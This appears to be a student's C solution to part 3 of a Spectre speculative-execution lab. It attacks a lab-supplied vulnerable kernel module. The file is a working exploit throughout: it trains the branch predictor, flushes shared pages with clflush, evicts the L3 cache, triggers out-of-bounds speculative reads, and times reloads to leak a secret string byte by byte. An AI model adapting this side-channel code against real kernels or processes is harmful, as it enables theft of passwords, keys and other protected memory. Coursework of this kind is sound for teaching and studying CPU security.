/*
 * Exploiting Speculative Execution
 *
 * Part 3
 */

#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

#include "labspectre.h"
#include "labspectreipc.h"

#define NUMBER_OF_TRIALS 100
#define L2_L3_THRESHOLD 120     // 118 (Threshold from Lab 2: 1.5.txt) + 2
#define NUMBER_OF_TRAINING_SAMPLES 10
#define PART3_LIMIT 4
#define L3_SIZE 11534336
#define CACHE_LINE_SIZE 64
#define NUM_CACHE_LINES_L3 (L3_SIZE / CACHE_LINE_SIZE)

// Iterates through the frequency array to find the top two most frequent values
void top_two_modes(int frequency[], int length, int *best, int *second_best) {
    int max_count = -1, second_max_count = -1;
    int most_occurring_value = -1, second_most_occurring_value = -1;

    for (int i = 0; i < length; i++) {
        if (frequency[i] > max_count) {
            // Moves the current highest count into the second-highest count
            second_max_count = max_count;
            second_most_occurring_value = most_occurring_value;

            max_count = frequency[i];
            most_occurring_value = i;
        } else if (frequency[i] > second_max_count) {
            second_max_count = frequency[i];
            second_most_occurring_value = i;
        }
    }

    *best = most_occurring_value;
    *second_best = second_most_occurring_value;
}

void evict_cache(uint64_t *buffer, size_t num_lines) {
    volatile uint64_t tmp;

    // Evicts the L3 cache using the eviction buffer
    // Also, writing to and reading from a cache line ensures it is brought to L1,
    // which is more effective than doing either operation alone
    for (int i = 0; i < num_lines; i++) {
        // Advances by 8 elements per iteration, resulting in the advancement of exactly 64 bytes;
        // ensures a one full cache line sweep per iteration
        buffer[i * 8] ^= 1;    // Writes to the eviction buffer
        tmp = buffer[i * 8];   // Reads the eviction buffer
    }

    asm volatile("mfence"); // Ensures all memory operations are finished before the attack starts
}

/*
 * call_kernel_part3
 * Performs the COMMAND_PART3 call in the kernel
 *
 * Arguments:
 *  - kernel_fd: A file descriptor to the kernel module
 *  - shared_memory: Memory region to share with the kernel
 *  - offset: The offset into the secret to try and read
 */
static inline void call_kernel_part3(int kernel_fd, char *shared_memory, size_t offset) {
    spectre_lab_command local_cmd;
    local_cmd.kind = COMMAND_PART3;
    local_cmd.arg1 = (uint64_t)shared_memory;
    local_cmd.arg2 = offset;

    write(kernel_fd, (void *)&local_cmd, sizeof(local_cmd));
}

/*
 * run_attacker
 *
 * Arguments:
 *  - kernel_fd: A file descriptor referring to the lab vulnerable kernel module
 *  - shared_memory: A pointer to a region of memory shared with the kernel
 */
int run_attacker(int kernel_fd, char *shared_memory) {
    char leaked_str[SHD_SPECTRE_LAB_SECRET_MAX_LEN];
    size_t current_offset = 0;

    printf("Launching attacker\n");

    // Allocates a buffer large enough to evict the L3 cache.
    // Empirically, we use 1.5x the number of cache lines to increase the likelihood of full eviction
    size_t num_eviction_lines_l3 = (size_t) (NUM_CACHE_LINES_L3 * 1.5);
    uint64_t *eviction_buffer = (uint64_t *) malloc(num_eviction_lines_l3 * CACHE_LINE_SIZE);
    if (!eviction_buffer) return EXIT_FAILURE;

    for (current_offset = 0; current_offset < SHD_SPECTRE_LAB_SECRET_MAX_LEN; current_offset++) {
        char leaked_byte;

        // [Part 3]- Fill this in!

        // Stores the frequency of each inferred value within a 100-sample window to reduce noise
        // by selecting the most frequent value
        int frequency[SHD_SPECTRE_LAB_SHARED_MEMORY_NUM_PAGES];
        memset(frequency, 0, sizeof(frequency));

        for (int i = 0; i < NUMBER_OF_TRIALS; i++) {
            for (int j = 0; j < NUMBER_OF_TRAINING_SAMPLES; j++) {
                // Trains the branch predictor to favor the if branch by calling the method with a small offset
                call_kernel_part3(kernel_fd, shared_memory, j % PART3_LIMIT);
            }

            // Evicts the entire 256-page memory region from cache using clflush
            for (int j = 0; j < SHD_SPECTRE_LAB_SHARED_MEMORY_NUM_PAGES; j++) {
                uintptr_t base_address = (uintptr_t) shared_memory;
                uintptr_t target_address = (uintptr_t) (base_address + SHD_SPECTRE_LAB_PAGE_SIZE * j);
                clflush((void *) target_address);
            }

            // Pressure-evicts L3 to force part3_limit to be uncached, increasing the speculative execution window
            evict_cache(eviction_buffer, num_eviction_lines_l3);

            // Invokes the victim function to leak a specific secret byte by setting the correct offset
            call_kernel_part3(kernel_fd, shared_memory, current_offset);

            // Reloads the memory region, timing each access and using the measured latency
            // to infer the value of the secret
            for (int j = 0; j < SHD_SPECTRE_LAB_SHARED_MEMORY_NUM_PAGES; j++) {
                uintptr_t base_address = (uintptr_t) shared_memory;
                uintptr_t target_address = (uintptr_t) (base_address + SHD_SPECTRE_LAB_PAGE_SIZE * j);
                uint64_t measured_time = time_access((void *) target_address);

                // If the access is below the threshold (i.e., "fast"), it was likely cached from speculative execution
                if (measured_time < L2_L3_THRESHOLD) {
                    frequency[j]++;
                }
            }
        }

        int best, second_best;
        top_two_modes(frequency, SHD_SPECTRE_LAB_SHARED_MEMORY_NUM_PAGES, &best, &second_best);
        leaked_byte = (char) best;

        if (leaked_byte == '\x00') {
            // Implements a confidence check to prevent premature termination
            if (frequency[best] == frequency[second_best]) {
                current_offset--;   // Retries the offset
                continue;
            }

            leaked_str[current_offset] = leaked_byte;
            break;
        }

        leaked_str[current_offset] = leaked_byte;
    }

    printf("\n\n[Part 3] We leaked:\n%s\n", leaked_str);

    free(eviction_buffer);
    close(kernel_fd);
    return EXIT_SUCCESS;
}
